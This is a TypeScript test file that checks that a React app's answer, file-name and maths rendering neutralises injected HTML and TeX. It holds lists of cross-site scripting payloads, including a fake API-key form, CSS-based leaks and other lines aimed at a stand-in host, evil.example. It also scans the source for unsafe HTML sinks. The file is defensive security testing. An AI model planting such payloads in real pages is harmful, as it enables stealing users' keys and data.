// @vitest-environment jsdom
// v1.6 (Phase 10) HTML sinks: an in-memory API key is realistically stolen by script or CSS
// running in this origin. Every place untrusted text reaches the DOM is listed and checked
// here with hostile payloads; the source scan at the bottom fails if a new raw-HTML sink
// appears anywhere in src/.
import { readdirSync, readFileSync, statSync } from 'node:fs'
import { join } from 'node:path'
import { createElement } from 'react'
import { renderToStaticMarkup } from 'react-dom/server'
import { describe, expect, it } from 'vitest'
import { TurnAnswer } from '../components/TurnAnswer'
import { makeTurn } from './historyFixtures'

const HOSTILE_HTML = [
  '<script>window.__pwned=1</script>',
  '<img src=x onerror="window.__pwned=1">',
  '<svg onload="window.__pwned=1"><circle r="1"/></svg>',
  '<svg><script>window.__pwned=1</script></svg>',
  '<math><mi xlink:href="javascript:alert(1)">x</mi></math>',
  '<a href="javascript:window.__pwned=1">x</a>',
  '<a href="JaVaScRiPt:alert(1)">x</a>',
  '<a href=" javascript:alert(1)">x</a>',
  '<a href="data:text/html,<script>alert(1)</script>">x</a>',
  '<a href="/relative/path">x</a>',
  '<a href="http://insecure.example">x</a>',
  '<a href="https://ok.example" target="_blank">x</a>',
  '<iframe srcdoc="<script>parent.__pwned=1</script>"></iframe>',
  '<object data="https://evil.example/x.swf"></object><embed src="https://evil.example/x">',
  '<form action="https://evil.example"><input name="key" placeholder="Re-enter your API key"><button>Go</button></form>',
  '<meta http-equiv="refresh" content="0;url=https://evil.example">',
  '<base href="https://evil.example/"><link rel="stylesheet" href="https://evil.example/x.css">',
  '<div style="background:url(https://evil.example/leak)">x</div>',
  '<style>input[value^="s"]{background:url(https://evil.example/s)}</style>',
  '<style>@import url(https://evil.example/x.css);</style>',
  '<img srcset="https://evil.example/a 1x">',
  '<a href="https://ok.example" ping="https://evil.example/ping">x</a>',
  '</style><script>window.__pwned=1</script>',
  '<noscript><p title="</noscript><img src=x onerror=alert(1)>"></noscript>',
]

function parse(html: string): HTMLElement {
  const host = document.createElement('div')
  host.innerHTML = html // jsdom: parsing only, scripts never run here
  return host
}

describe('answer text, file names, PDF text (React text nodes)', () => {
  it('an answer full of markup renders as text, never as elements', () => {
    const hostile = '<script>window.__pwned=1</script><img src=x onerror=alert(1)><a href="javascript:x">l</a><style>*{display:none}</style> (Doc 1, page 1)'
    const html = renderToStaticMarkup(createElement(TurnAnswer, { turn: makeTurn(), text: hostile }))
    const host = parse(html)
    expect(host.querySelectorAll('script, img, style, a[href^="javascript"]').length).toBe(0)
    expect(host.textContent).toContain('<script>window.__pwned=1</script>')
  })

  it.each(HOSTILE_HTML)('%s in an answer never becomes an element', (payload) => {
    const host = parse(renderToStaticMarkup(createElement(TurnAnswer, { turn: makeTurn(), text: `Before ${payload} after` })))
    expect(host.querySelectorAll('script, img, svg, math, iframe, object, embed, form, input, button, meta, base, link, style, [style], [href]').length).toBe(0)
  })
})

describe('model maths (v1.8: Markdown MathSpan, renderMath)', () => {
  const HOSTILE_TEX = [
    '\\href{javascript:alert(1)}{x}',
    '\\url{javascript:alert(1)}',
    '\\htmlStyle{background:url(https://evil.example/x)}{x}',
    '\\htmlClass{x}{y}',
    '\\htmlId{x}{y}',
    '\\includegraphics{https://evil.example/x.png}',
    '</math><img src=x onerror=alert(1)>',
    '\\text{<script>alert(1)</script>}',
    '\\bad{',
  ]
  it.each(HOSTILE_TEX)('renders %s inertly: MathML or text, no links, styles or HTML elements', (tex) => {
    const html = renderToStaticMarkup(createElement(TurnAnswer, { turn: makeTurn(), text: `$${tex}$ and $$${tex}$$` }))
    const host = parse(html)
    for (const math of host.querySelectorAll('[data-math]')) {
      expect(math.querySelectorAll('script, img, a, iframe, style, [style], [href], [src]').length, tex).toBe(0)
      for (const el of math.querySelectorAll('*')) for (const attr of el.getAttributeNames()) expect(attr.startsWith('on'), attr).toBe(false)
    }
    expect(html).not.toMatch(/javascript:|onerror=|<script/i)
  })
})

// The inventory: the only raw-HTML sink in src/ is Markdown's maths, KaTeX through DOMPurify. Anything else listed here fails the build until it is reviewed.
describe('raw-HTML sink inventory (src/, tests excluded)', () => {
  const root = join(__dirname, '..')
  const files: string[] = []
  const walk = (dir: string) => {
    for (const name of readdirSync(dir)) {
      const p = join(dir, name)
      if (statSync(p).isDirectory()) walk(p)
      else if (/\.(ts|tsx)$/.test(name) && !/\.test\.tsx?$/.test(name)) files.push(p)
    }
  }
  walk(root)
  const hits = (pattern: RegExp) =>
    files.flatMap((f) => readFileSync(f, 'utf8').split('\n').flatMap((line, i) => (pattern.test(line) && !/^\s*(\/\/|\*)/.test(line) ? [`${f.slice(root.length + 1)}:${i + 1}`] : [])))

  it('exactly one dangerouslySetInnerHTML: Markdown maths, through its sanitizer', () => {
    expect(hits(/dangerouslySetInnerHTML/).map((l) => l.split(':')[0])).toEqual(['components/Markdown.tsx'])
    const md = readFileSync(join(root, 'components/Markdown.tsx'), 'utf8')
    expect(md.match(/__html: renderMath\(/g)).toHaveLength(1)
    // renderMath = KaTeX (MathML output, trust off) then DOMPurify's MathML profile, no style attributes.
    const math = readFileSync(join(root, 'lib/math.ts'), 'utf8')
    expect(math).toContain("output: 'mathml'")
    expect(math).toContain('trust: false')
    expect(math).toContain('USE_PROFILES: { mathMl: true }')
    expect(math).toContain("FORBID_ATTR: ['style']")
  })

  it.each([
    ['innerHTML/outerHTML', /\.(inner|outer)HTML\b/],
    ['insertAdjacentHTML', /insertAdjacentHTML/],
    ['srcdoc', /srcdoc|srcDoc/],
    ['document.write', /document\.write/],
    ['eval', /\beval\(/],
    ['new Function', /new Function\b/],
    ['javascript: URL', /['"`]javascript:/i],
    ['createContextualFragment', /createContextualFragment/],
  ])('no %s', (_name, pattern) => {
    expect(hits(pattern)).toEqual([])
  })

  it('every target="_blank" has rel="noopener noreferrer"', () => {
    for (const f of files.filter((p) => p.endsWith('.tsx'))) {
      const src = readFileSync(f, 'utf8')
      for (const m of src.matchAll(/<a\b[^>]*target="_blank"[^>]*>/gs)) expect(m[0], f).toMatch(/rel="noopener noreferrer( nofollow)?"/)
    }
  })
})
